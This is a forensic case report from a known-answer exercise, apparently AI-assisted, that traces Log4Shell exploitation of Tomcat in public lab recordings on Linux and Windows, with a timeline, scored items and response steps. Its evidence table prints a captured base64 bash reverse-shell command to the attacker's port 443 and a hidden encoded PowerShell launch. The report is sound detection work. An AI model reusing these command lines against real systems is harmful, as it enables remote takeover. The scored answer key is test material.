# C5: Log4Shell on a Java web application

**Known-answer exercise on a public lab recording, not a real incident.** Prepared with an AI assistant, which wrote the queries and this report.

**Result: found 3 of 3** registered items. The questions and items were fixed in [PREREG.md](../PREREG.md) before any query was run. The queries were written after the files had been read offline, as the changelog there says.

All times are UTC, from `TimeCreated`. `c667:79`-style references are the start of the file's `FileId` and the event's `EventIndex`. Passwords, hashes and long encoded text are removed, and addresses are written so they cannot be clicked.

## Summary

In both recordings a web application running on Tomcat contacted the attacker's LDAP port and started a shell program, which connected to the attacker's port 443: a reverse shell on Linux, a hidden download with PowerShell on Windows. The Linux recording is from 11 May, the Windows one from 13 May 2022.

## What happened

**Linux, 11 May.** The Java process on UBUNTU5 connected to 192.168.2[.]6 on port 1389 (`c667:5`) and then on port 8888 (`c667:6`). It started bash with a base64 command (`c667:7`). Decoded, the command opens an interactive shell to port 443, and bash made that connection (`c667:32`). Seconds later whoami ran in it (`c667:79`).

**Windows, 13 May.** tomcat9.exe on WORKSTATION5 connected to 192.168.3[.]5 on port 1389 (`959e:15`) and started a hidden PowerShell with an encoded command (`69ce:27`). The command downloads more code over HTTP and runs it, and PowerShell connected to port 443 (`69ce:447`).

## Timeline

### 2022-05-11

| Time (UTC) | Computer | What the event shows | Event |
|---|---|---|---|
| 18:10:21 | UBUNTU5 | Linux: Java connects to port 1389 | `c667:5` |
| 18:10:21 | UBUNTU5 | Linux: Java connects to port 8888 | `c667:6` |
| 18:10:22 | UBUNTU5 | Linux: Java starts bash with a base64 command | `c667:7` |
| 18:10:22 | UBUNTU5 | Linux: bash connects to port 443 | `c667:32` |
| 18:10:33 | UBUNTU5 | Linux: whoami runs in the shell | `c667:79` |

### 2022-05-13

| Time (UTC) | Computer | What the event shows | Event |
|---|---|---|---|
| 08:54:07 | WORKSTATION5 | Windows: tomcat9.exe connects to port 1389 | `959e:15` |
| 08:54:08 | WORKSTATION5 | Windows: tomcat9.exe starts hidden PowerShell | `69ce:27` |
| 08:54:09 | WORKSTATION5 | Windows: PowerShell connects to port 443 | `959e:34` |

## Scored items

| Item | What the evidence must show | ATT&CK | Result | Evidence, or why not |
|---|---|---|---|---|
| J1 | The Java process connects to the attacker's LDAP or HTTP port (1389 or 8888) | T1190 | **Found** | Found in both variants. Linux: java to ports 1389 and 8888. Windows: tomcat9.exe to port 1389. tomcat9.exe is the Windows service program that runs Java inside itself, so no java.exe appears. `c667:5`. `c667:6`. `7982:0`. `69ce:35`. `959e:15`. |
| J2 | The Java process starts a shell or command | T1203 | **Found** | Found in both variants. Linux: java starts bash. Windows: tomcat9.exe starts powershell.exe. `c667:7`. `20ca:5`. `69ce:27`. `959e:16`. |
| J3 | A reverse shell connects to the attacker's listener (port 443) | T1059 | **Found** | Found on Linux only: bash connects to port 443, as its decoded command says. Not counted on Windows: powershell.exe also connects to port 443, but its command is a download over HTTP and not a reverse shell. See the query `J3-near`. `c667:32`. `7982:3`. |

## Evidence

Queries are in [`queries/cases/C5`](../queries/cases/C5), their saved output in [`evidence/cases/C5.json`](../evidence/cases/C5.json). They ran on 2026-12-24 16:12 UTC. The key events, as the queries returned them:

| Event | Shows |
|---|---|
| `c667:5` | `/usr/lib/jvm/java-8-openjdk-amd64/jre/bin/java -> 192.168.2[.]6:1389` |
| `c667:6` | `java -> 192.168.2[.]6:8888` |
| `7982:0` | `java -> 192.168.2[.]6:8888` |
| `69ce:35` | `C:\ProgramData\chocolatey\lib\Tomcat\tools\apache-tomcat-9.0.62\bin\tomcat9.exe -> 192.168.3[.]5:1389` |
| `959e:15` | `\device\harddiskvolume2\programdata\chocolatey\lib\tomcat\tools\apache-tomcat-9.0.62\bin\tomcat9.exe -> 192.168.3[.]5:1389` |
| `c667:7` | `/usr/lib/jvm/java-8-openjdk-amd64/jre/bin/java started: bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjIuNi80NDMgMD4mMQo=}\|{base64,-d}\|{bash,-i}` |
| `20ca:5` | `account tomcat started: bash -c "{echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjIuNi80NDMgMD4mMQo=}\|{base64,-d}\|{bash,-i}"` |
| `69ce:27` | `C:\ProgramData\chocolatey\lib\Tomcat\tools\apache-tomcat-9.0.62\bin\tomcat9.exe started: powershell.exe -NonI -W Hidden -NoP -Exec Bypass -Enc <long encoded text removed>` |
| `959e:16` | `C:\ProgramData\chocolatey\lib\Tomcat\tools\apache-tomcat-9.0.62\bin\tomcat9.exe started: powershell.exe -NonI -W Hidden -NoP -Exec Bypass -Enc <long encoded text removed>` |
| `c667:32` | `bash -> 192.168.2[.]6:443` |
| `7982:3` | `bash -> 192.168.2[.]6:443` |

## Answers to the registered questions

1. **Which process was exploited, and what did it start?** Tomcat's Java process. On Linux it is java and started bash (`c667:7`); on Windows it is tomcat9.exe and started PowerShell (`69ce:27`).
2. **Which outside address did it contact, and on which ports?** Linux: 192.168.2[.]6 on ports 1389, 8888 and 443. Windows: 192.168.3[.]5 on ports 1389 and 443.
3. **Did the attacker get a shell?** Yes on Linux: the shell connected out and whoami ran in it (`c667:79`). On Windows PowerShell ran a command that downloads and runs code (`69ce:27`), and connected to the attacker's server (`69ce:447`). That gives remote control if it worked, but the files show no command that came through it.
4. **How do the two variants differ in the logs?** On Linux, Java connected to port 8888 as well, which fits loading code from there; no such connection was found on Windows. Linux used a reverse shell, Windows a download that runs in memory. The Linux command can be read after decoding, the Windows one is long and encoded. The Linux files are syslog text and connection records, the Windows ones are Security and Sysmon events.

## Impact

In the lab, the attacker could run commands as the web server's account: tomcat on Linux and LOCAL SERVICE on Windows. Neither is an administrator account. Everything that the web application can read has to be treated as exposed.

## Response steps

What a responder would do if this were a live case:

1. Isolate both servers and stop Tomcat.
2. Block outgoing connections from web servers, except to known addresses. That alone would have stopped this attack at its first step.
3. Update Log4j in every application, not only this one, and search for the vulnerable version in all Java software.
4. Search web server logs for jndi strings, and all connection logs for ports 1389 and 8888.
5. Replace the passwords and keys stored in the web application's settings.

## Lessons

- A web server's Java process that starts a shell is the strongest signal, and it looks the same on both systems.
- A rule that looks only for java.exe misses the Windows variant, because the process there is tomcat9.exe.
- Port 443 does not mean HTTPS. The program behind the connection matters more than the port.

## Also seen, not scored

- The command whoami ran in the Linux shell (`c667:79`) (T1033).
- The connection records of the Linux host appear to carry the start of a time window, because their times are earlier than the matching Sysmon events (`7982:0`). They are not used in the timeline.

## Data

| FileId | File | Events | First | Last | Odd dates | BITS client events |
|---|---|---|---|---|---|---|
| `7982120483aacfc5` | vminsights_vmconnection_log4shell_cve2021_44228_jndi_reference.zip | 5 | 2022-05-11T18:09:38 | 2022-05-11T18:09:38 | 0 | 0 |
| `c667b9e7e3a7969e` | syslog_sysmon_log4shell_cve2021_44228_jndi_reference.zip | 93 | 2022-05-11T18:10:20 | 2022-05-11T18:10:33 | 0 | 0 |
| `20ca2d3371daca5b` | syslog_auoms_auditd_log4shell_cve2021_44228_jndi_reference.zip | 50 | 2022-05-11T18:10:21 | 2022-05-11T18:10:33 | 0 | 0 |
| `959e1c5c8f84f843` | securityauditing_log4shell_cve2021_44228_java_serialized_object.zip | 39 | 2022-05-13T08:54:05 | 2022-05-13T08:54:11 | 0 | 0 |
| `69ce1f900d72243f` | sysmon_log4shell_cve2021_44228_java_serialized_object.zip | 487 | 2022-05-13T08:54:06 | 2022-05-13T08:54:11 | 0 | 0 |

Odd dates are events more than 30 days from the middle of their file. By the registered rule they would be left out of the timeline and evidence.

## Documentation used

- dataset: https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/compound/_metadata/Log4Shell.yaml
- lab: https://github.com/Cyb3rWard0g/log4jshell-lab/blob/b5aac686824df9d5f6716c6ff68826c6d5a8659f/research-notes/2021-12-11_01-CVE-2021-44228-simulation.md

Known limits from the plan: Each item needs evidence in at least one variant; results are shown per variant. Ports are from the lab notes and may have been changed for the recording. There is no web server log, so the HTTP request itself is not scored.

This page is generated by `scripts/cases.py report`.
